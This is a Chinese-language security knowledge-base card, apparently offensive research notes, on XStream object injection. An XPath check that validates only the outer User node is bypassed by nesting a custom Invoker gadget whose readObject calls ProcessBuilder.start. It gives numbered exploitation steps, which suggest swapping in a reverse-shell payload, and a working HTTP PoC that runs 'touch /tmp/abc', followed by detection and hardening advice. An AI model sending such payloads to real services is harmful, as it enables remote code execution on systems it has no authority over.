---
id: web-java-deserialization-xstream-nested-custom-readobject-invoker-method-rce
title: XStream 对象注入：XPath 只选 User 节点但允许嵌套任意子类，Invoker.readObject 反射调用任意无参方法执行 ProcessBuilder
type: scenario
domain: web
path: web/java/deserialization/xstream
technique: xstream-nested-custom-gadget-xpath-type-check-bypass
tags:
- java
- xstream
- deserialization
- object-injection
- spring
- xpath
- gadget
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1215
  verified_at: '2026-12-14T05:07:46+08:00'
  notes: 已对照原文全文与 10 张图核对：图09 XStream POST 嵌套 Invoker 返回 Successfully unserialized；图10 /tmp/abc 生成证明 ProcessBuilder start 执行；XPath 只选 User 节点、嵌套 custom serialization、Invoker.readObject 反射调用无参方法均与原文一致。包名已脱敏为示意值，无日号与作者包名。未执行 PoC。
url: /docs/web/java/deserialization/xstream/web-java-deserialization-xstream-nested-custom-readobject-invoker-method-rce/
draft: false
kb_aliases:
- XStream 对象注入
- Invoker readObject gadget
- XPath 类型校验绕过
- Spring RequestBody XML XStream
- XStream 任意类实例化
- 嵌套子节点绕过类型限制
---

## 一句话结论

Spring 应用用 `@RequestBody` 接收 XML，解析为 `Document` 后用 XPath `//com.xxx.User[@serialization='custom'][1]` 只选择 `User` 节点、再对节点字符串执行 `XStream.fromXML`；虽然顶层类型被限定为 `User`，但 XML 中可以在 `User` 内嵌套任意子节点（如应用自带的 `Invoker`），XStream 会实例化嵌套类并触发其 `readObject`——`Invoker.readObject` 用字符串数组构造攻击者指定的类并调用其无参方法，传入 `java.lang.ProcessBuilder` 与 `start` 即可执行任意命令。

## 原理

- **XStream 的类实例化范围**：`XStream.fromXML` 按 XML 中的类名节点实例化任意可加载类（未启用安全框架/白名单时），并不局限于外层节点类型；嵌套在 `User` 内的 `<com.xxx.Invoker serialization="custom">` 会被一并创建并反序列化。
- **XPath 校验的盲区**：应用只验证「被选中的节点是 `User`」，用于防止反序列化其他类型；但 XPath 选择的是外层节点，嵌套子节点的类型不在校验范围内。攻击者在合法 `User` 节点内放一个危险子对象即可绕过类型限制。
- **自定义 gadget 语义**：`Invoker` 实现了 `Serializable`，其 `readObject` 从流中读取 `String[] a`、`String c`、`String m`，用 `a` 调用 `Class.forName(c)` 的 `String[]` 构造器创建对象，再反射调用该对象的无参方法 `m`。选择 `c=java.lang.ProcessBuilder`、`a={"touch","/tmp/abc"}`、`m=start`，反序列化过程即完成命令执行。
- **为什么需要 `serialization="custom"`**：XStream 对实现 `Serializable` 且含自定义 `readObject/writeObject` 的类使用 custom serialization 形式，按 `<default>` 字段序列化；攻击者按同样结构构造 XML 即可让 XStream 走 `readObject` 路径。
- **前置条件**：XStream 未配置类型白名单/安全框架（旧版本默认允许任意类）；应用 classpath 中存在可被利用的类（本例为应用自带的 `Invoker`，真实目标中也可换用库内 gadget）；XPath 只做外层类型选择。

## 触发条件

- 接口接收 XML（如 Spring `@RequestBody` 映射为 `Document`/字符串），并对其中节点执行 `XStream.fromXML`。
- 应用只校验外层节点类型（XPath/节点名/正则），未禁止嵌套子节点携带其他类。
- XStream 未启用安全框架/白名单，或白名单允许了可用的 gadget 类。
- classpath 中存在可执行命令/调用任意方法的类（自定义 `readObject` 类、ProcessBuilder 组合类等）。

## 利用步骤

1. 找到接收 XML 的反序列化端点（如 `POST /unserialize`，Content-Type `text/xml`）。
2. 构造合法外层对象：`<com.xxx.User serialization="custom">`，包含正常 `default` 字段（`email`、`name`）以通过业务校验。
3. 在 `User` 内嵌套危险子对象：`<com.xxx.Invoker serialization="custom">`，`default` 中给出 `a`（字符串数组）、`c`（目标类名）、`m`（无参方法名）。
4. 发送 XML；若响应显示 `Successfully unserialized User{...}`，说明反序列化已执行。
5. 验证命令执行：如 `c=java.lang.ProcessBuilder`、`a={"touch","/tmp/abc"}`、`m=start`，检查 `/tmp/abc` 是否生成；替换为反弹 shell/写文件载荷。
6. 若目标 XStream 有白名单，先枚举允许类型或改用库内已公开 gadget（PriorityQueue/JNDI 等），思路仍是“外层合法类型 + 嵌套危险对象”。

## PoC

```http
POST /<应用路径>/unserialize HTTP/1.1
Host: target:8080
Content-Type: text/xml
Content-Length: 609

<com.example.app.User serialization="custom">
  <com.example.app.User>
    <default>
      <email>peter@gmail.com</email>
      <name>Peter</name>
    </default>
    <com.example.app.Invoker serialization="custom">
      <com.example.app.Invoker>
        <default>
          <a>
            <string>touch</string>
            <string>/tmp/abc</string>
          </a>
          <c>java.lang.ProcessBuilder</c>
          <m>start</m>
        </default>
      </com.example.app.Invoker>
    </com.example.app.Invoker>
  </com.example.app.User>
</com.example.app.User>
```

```text
响应：Successfully unserialized User{name='Peter', email='peter@gmail.com'}
结果：目标机 /tmp/abc 被创建（touch 执行成功）
```

说明：类名/包名为原文演示环境值，真实目标需替换为目标 classpath 中的类；未在本环境复跑。

## 变体与关联

- **库内 gadget 链**：XStream 的公开 CVE 链（PriorityQueue/JNDI、EventHandler、TemplatesImpl 等）见 [[web-java-deserialization-xstream-cve-2021-21344-priorityqueue-jaxb-jdbcrowset-jndi]]、[[web-java-deserialization-xstream-sortedset-dynamicproxy-eventhandler-processbuilder]]；本卡的不同点在于「应用自定义 readObject 类 + 外层类型校验被嵌套绕过」，不依赖 XStream 版本 CVE。
- **任意方法调用 gadget**：同类「反序列化触发任意无参方法」的思路见 [[web-java-deser-vaadin-methodproperty-arbitrary-method-invoke]]、[[web-java-deser-spring-aop-exposeinvocation-arbitrary-noarg-method]]。
- **变体**：外层类型可换成任意被 XPath/节点名校验的类；嵌套层级可更深；`Invoker` 的字段名/结构随目标类变化，需先审源码或枚举 classpath；也可在 `User` 的其他对象字段中放入 gadget。
- **边界**：XStream 启用安全框架/白名单且未放行 gadget 类时失效；XPath 若对整棵子树做类型校验或改用安全反序列化（JSON/显式映射）则不成立；需要 classpath 中存在可利用类。

## 检测与防御

- **代码层**：不要对不可信 XML 调用 `XStream.fromXML`；如必须使用，启用 XStream 安全框架并配置严格白名单（只允许业务 DTO），禁用 `serialization="custom"` 等可触发 `readObject` 的形式。
- **校验层**：类型校验必须覆盖整棵对象树，而不是只选外层节点；对外层节点的嵌套子元素做类型白名单/拒绝未知元素。
- **检测**：请求 XML 中出现 `serialization="custom"`、`ProcessBuilder`、`java.lang.Runtime`、`readObject` 相关类名或嵌套多层未知节点；反序列化端点返回对象字符串；进程在反序列化后派生子进程。
- **加固**：升级 XStream 并开启安全框架；最小化 classpath 中的危险类；对反序列化接口做认证、限流与内容类型校验。
